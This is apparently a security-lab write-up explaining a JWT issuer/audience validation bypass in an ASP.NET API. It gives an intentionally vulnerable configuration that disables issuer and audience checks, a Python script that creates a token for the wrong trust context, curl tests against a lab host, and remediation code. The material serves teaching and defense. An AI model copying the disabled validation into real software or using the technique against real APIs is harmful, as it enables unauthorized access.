# JWT-05 — Issuer / Audience Validation Bypass

## Overview

This scenario demonstrates a JWT validation vulnerability caused by disabling issuer (`iss`) and audience (`aud`) validation.

The application correctly validates the token's cryptographic signature and lifetime, but deliberately accepts tokens regardless of who issued them or which application they were intended for.

As a result, a cryptographically valid and non-expired JWT created for a different trust context can authenticate against the vulnerable endpoint.

This scenario demonstrates an important JWT security principle:

> A valid signature does not prove that a token was issued by the expected authority or intended for the current application.

---

## Vulnerability

JSON Web Tokens commonly use the following claims to establish their trust context:

- `iss` — identifies the authority that issued the token;
- `aud` — identifies the intended recipient or application;
- `exp` — defines the token expiration time.

A secure JWT validation process should verify all applicable properties:

```text
Signature
Issuer
Audience
Lifetime
```

In this scenario, the vulnerable authentication scheme deliberately disables:

```csharp
ValidateIssuer = false;
ValidateAudience = false;
```

while keeping signature and lifetime validation enabled.

The application therefore accepts an otherwise valid JWT even when its issuer and audience do not match the expected security context.

---

## Attack Flow

```text
                  JWT
                   │
                   ▼
          Signature valid?
                   │
                  YES
                   ▼
           Lifetime valid?
                   │
                  YES
                   ▼
       Issuer / Audience wrong
                   │
          ┌────────┴─────────┐
          │                  │
          ▼                  ▼
   Secure endpoint     Vulnerable endpoint
   validates iss/aud     ignores iss/aud
          │                  │
          ▼                  ▼
  401 Unauthorized         200 OK
```

---

## Vulnerable Configuration

The vulnerable authentication scheme is isolated from the default secure JWT configuration:

```csharp
.AddJwtBearer("InvalidIssuerAudienceJwt", options =>
{
    options.TokenValidationParameters = new TokenValidationParameters
    {
        // INTENTIONALLY VULNERABLE:
        // Tokens from any issuer and intended for any audience are accepted.
        ValidateIssuer = false,
        ValidateAudience = false,

        ValidateIssuerSigningKey = true,
        IssuerSigningKey = new SymmetricSecurityKey(
            Encoding.UTF8.GetBytes(jwtSettings.Key)),

        ValidateLifetime = true,
        ClockSkew = TimeSpan.Zero
    };
});
```

The important distinction is:

```text
Signature validation  → ENABLED
Lifetime validation   → ENABLED
Issuer validation     → DISABLED
Audience validation   → DISABLED
```

JWT-05 therefore demonstrates an incomplete trust-context validation rather than a signature-validation failure.

---

## Vulnerable Endpoint

The vulnerable endpoint explicitly uses the `InvalidIssuerAudienceJwt` authentication scheme:

```csharp
app.MapGet("/api/vulnerable/issuer-audience/profile",
        (ClaimsPrincipal user) =>
        {
            return Results.Ok(new
            {
                message = "JWT with untrusted issuer/audience accepted.",
                warning = "Issuer and audience validation are disabled.",
                username = user.Identity?.Name,
                role = user.FindFirst(ClaimTypes.Role)?.Value
            });
        })
    .RequireAuthorization(policy =>
    {
        policy.AuthenticationSchemes.Add("InvalidIssuerAudienceJwt");
        policy.RequireAuthenticatedUser();
    });
```

Because issuer and audience validation are disabled, a token belonging to another trust context can still create an authenticated identity.

---

# Exploitation

## Step 1 — Create a JWT for a Different Trust Context

For controlled testing, a JWT was generated using the legitimate laboratory signing key.

The token contains:

```text
Signature  → Valid
Expiration → Valid
Issuer     → Incorrect
Audience   → Incorrect
```

Example Python script:

```python
import jwt
import time

secret = "LAB_SIGNING_KEY"

now = int(time.time())

payload = {
    "sub": "1",
    "unique_name": "alice",
    "http://schemas.microsoft.com/ws/2008/06/identity/claims/role": "User",

    "exp": now + 1800,

    # Deliberately incorrect trust context
    "iss": "Untrusted.External.Service",
    "aud": "Different.Application"
}

token = jwt.encode(
    payload,
    secret,
    algorithm="HS256"
)

print(token)
```

The token is correctly signed and has not expired.

However, its trust context does not match the API.

The secure application expects:

```text
Issuer   → Murayama.JwtSecurityLab
Audience → Murayama.JwtSecurityLab.Client
```

while the test token contains:

```text
Issuer   → Untrusted.External.Service
Audience → Different.Application
```

---

## Step 2 — Store the Test Token

The token was stored in an environment variable:

```bash
WRONG_CONTEXT_TOKEN=$(python3 forge-wrong-issuer-audience.py)
```

The value can be inspected with:

```bash
echo "$WRONG_CONTEXT_TOKEN"
```

---

## Step 3 — Test the Secure Endpoint

The token was first submitted to the normal authenticated profile endpoint:

```bash
curl -i http://<LAB_HOST>:5227/api/profile \
  -H "Authorization: Bearer $WRONG_CONTEXT_TOKEN"
```

### Result

```text
HTTP/1.1 401 Unauthorized
```

During the laboratory test, the authentication middleware reported an audience validation failure:

```text
WWW-Authenticate: Bearer error="invalid_token",
error_description="The audience '(null)' is invalid"
```

The secure endpoint therefore rejected the JWT.

This is the expected behavior because the token does not belong to the application's trusted issuer/audience context.

---

## Step 4 — Test the Vulnerable Endpoint

The exact same JWT was then submitted to:

```bash
curl -i http://<LAB_HOST>:5227/api/vulnerable/issuer-audience/profile \
  -H "Authorization: Bearer $WRONG_CONTEXT_TOKEN"
```

### Result

```text
HTTP/1.1 200 OK
```

The application returned:

```json
{
  "message": "JWT with untrusted issuer/audience accepted.",
  "warning": "Issuer and audience validation are disabled.",
  "username": "alice",
  "role": "User"
}
```

The same token that was rejected by the secure endpoint successfully authenticated against the vulnerable endpoint.

---

# Result Comparison

| Test | Signature | Lifetime | Issuer / Audience | Result |
|---|---|---|---|---|
| Secure endpoint | Valid | Valid | Invalid | `401 Unauthorized` |
| Vulnerable endpoint | Valid | Valid | Invalid | `200 OK` |

No modification was made to the JWT between the two requests.

The behavioral difference is caused entirely by the validation policy.

```text
/api/profile
      │
      ▼
ValidateIssuer   = true
ValidateAudience = true
      │
      ▼
Trust context rejected
      │
      ▼
401 Unauthorized
```

versus:

```text
/api/vulnerable/issuer-audience/profile
      │
      ▼
ValidateIssuer   = false
ValidateAudience = false
      │
      ▼
Trust context ignored
      │
      ▼
200 OK
```

---

# Why the Attack Works

A cryptographic signature answers an important question:

```text
Was this token modified after it was signed?
```

It does not, by itself, answer:

```text
Should this application trust this issuer?
```

or:

```text
Was this token intended for this application?
```

Those questions are addressed by issuer and audience validation.

Therefore:

```text
Valid signature
      ≠
Valid trust context
```

If multiple applications or services share signing infrastructure, failing to validate issuer or audience can allow a token created for one security context to be accepted by another.

---

# Security Impact

Improper issuer or audience validation can result in tokens being accepted outside their intended security boundary.

Potential consequences include:

- authentication using tokens intended for another application;
- cross-service token reuse;
- broken trust boundaries between APIs;
- unauthorized access to protected resources;
- privilege abuse depending on trusted claims;
- increased impact of shared signing keys or identity infrastructure.

The actual severity depends on the architecture and the relationships between token issuers, audiences, applications, and signing keys.

---

# Root Cause

The root cause is incomplete JWT validation.

The application deliberately disables:

```csharp
ValidateIssuer = false;
ValidateAudience = false;
```

while still accepting the resulting authenticated identity.

The failure can be summarized as:

```text
Cryptographic authenticity validated
                +
Trust context not validated
                ↓
Token accepted outside intended context
```

---

# Remediation

Issuer and audience validation should remain enabled whenever those claims form part of the application's trust model.

A secure configuration should explicitly define the trusted issuer and audience:

```csharp
options.TokenValidationParameters = new TokenValidationParameters
{
    ValidateIssuer = true,
    ValidIssuer = jwtSettings.Issuer,

    ValidateAudience = true,
    ValidAudience = jwtSettings.Audience,

    ValidateIssuerSigningKey = true,
    IssuerSigningKey = new SymmetricSecurityKey(
        Encoding.UTF8.GetBytes(jwtSettings.Key)),

    ValidateLifetime = true,
    ClockSkew = TimeSpan.Zero
};
```

Applications should not determine trusted issuers or audiences based solely on values supplied by the incoming token.

The trust policy must be defined by the server.

---

# Issuer Validation

The `iss` claim identifies the authority responsible for issuing the JWT.

For example:

```json
{
  "iss": "Murayama.JwtSecurityLab"
}
```

A server expecting this issuer should reject tokens containing:

```json
{
  "iss": "Untrusted.External.Service"
}
```

even if the token has an otherwise valid signature.

Issuer validation establishes which authority the application trusts to create identities.

---

# Audience Validation

The `aud` claim identifies the intended recipient of the token.

For example:

```json
{
  "aud": "Murayama.JwtSecurityLab.Client"
}
```

A token issued for:

```json
{
  "aud": "Different.Application"
}
```

should not normally be accepted by the current API.

Audience validation helps prevent tokens issued for one service from being reused against another.

---

# Comparison with Previous Scenarios

| ID | Vulnerability | Validation Failure | Token Signature |
|---|---|---|---|
| JWT-01 | Signature Validation Bypass | Signature | Invalid |
| JWT-02 | `alg:none` Bypass | Algorithm / signature | Missing |
| JWT-03 | Weak HMAC Secret | Signing-key security | Valid |
| JWT-04 | Token Expiration Bypass | Lifetime | Valid |
| JWT-05 | Issuer / Audience Validation Bypass | Trust context | Valid |

The attack progression now demonstrates several independent JWT trust properties:

```text
JWT-01 → Can the payload be modified?
JWT-02 → Can the signature be removed?
JWT-03 → Can the signing secret be recovered?
JWT-04 → Is an expired token still accepted?
JWT-05 → Is a token for another trust context accepted?
```

---

# Security Classification

This scenario is primarily related to improper authentication and JWT validation.

Relevant classifications include:

- **CWE-287 — Improper Authentication**
- **OWASP API2:2023 — Broken Authentication**
- **OWASP Top 10 A07:2021 — Identification and Authentication Failures**

Depending on the affected architecture, a real-world issue may also be described as improper JWT issuer validation, improper audience validation, or cross-service token acceptance.

---

# Evidence

## Secure Endpoint Rejects Wrong Audience

![Secure endpoint rejects JWT with wrong audience](../screenshots/JWT-05/01-secure-endpoint-rejects-wrong-audience.png)

The secure authentication scheme validates the token's trust context and returns:

```text
401 Unauthorized
```

The observed response identifies the audience as invalid.

---

## Vulnerable Endpoint Accepts Wrong Trust Context

![Vulnerable endpoint accepts JWT with wrong issuer and audience](../screenshots/JWT-05/02-vulnerable-endpoint-accepts-wrong-context.png)

The vulnerable authentication scheme ignores issuer and audience validation and returns:

```text
200 OK
```

using the exact same JWT.

---

# Key Takeaway

JWT validation is not limited to checking a cryptographic signature.

A token must also belong to the correct trust context.

```text
Signature
   +
Issuer
   +
Audience
   +
Lifetime
   +
Authorization
   ↓
Trusted request
```

A correctly signed JWT intended for another issuer/audience relationship should not automatically be trusted by the current application.